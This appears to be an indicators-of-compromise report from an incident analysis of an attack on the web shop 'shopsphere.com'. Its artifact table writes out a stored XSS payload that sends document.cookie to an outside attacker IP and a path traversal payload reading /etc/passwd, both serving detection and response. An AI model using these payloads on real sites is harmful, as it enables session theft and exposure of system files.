# Indicators of Compromise

## Network Indicators

| Type | Value | Context |
|---|---|---|
| IPv4 | `111.224.180.128` | Attacker: brute-forcing, XSS injection, path traversal, cookie exfiltration destination |
| IPv4 | `73.124.17.52` | Targeted web server |
| IPv4 | `135.143.142.5` | Administrator client whose session was stolen |
| Hostname | `shopsphere.com` | Targeted web site (HTTP `Host` header) |
| URI | `/reviews.php` | Page storing the XSS payload |
| URI | `/admin/log_viewer.php` | Script vulnerable to path traversal |
| URL | `http://111.224.180.128/` | Exfiltration endpoint in the XSS payload |

## Host and File Indicators

| Type | Value | Context |
|---|---|---|
| Path | `/etc/passwd` | File requested through path traversal |
| Parameter | `file` | Vulnerable parameter of `log_viewer.php` |

## Attacker Artifacts

| Type | Value |
|---|---|
| Tool | `gobuster` (`User-Agent: gobuster/3.6`) |
| XSS payload | `fetch('http://111.224.180.128/' + document.cookie)` |
| Traversal payload | `../../../../../etc/passwd` |
| Stolen session ID | `[REDACTED]` (invalidate all active sessions) |

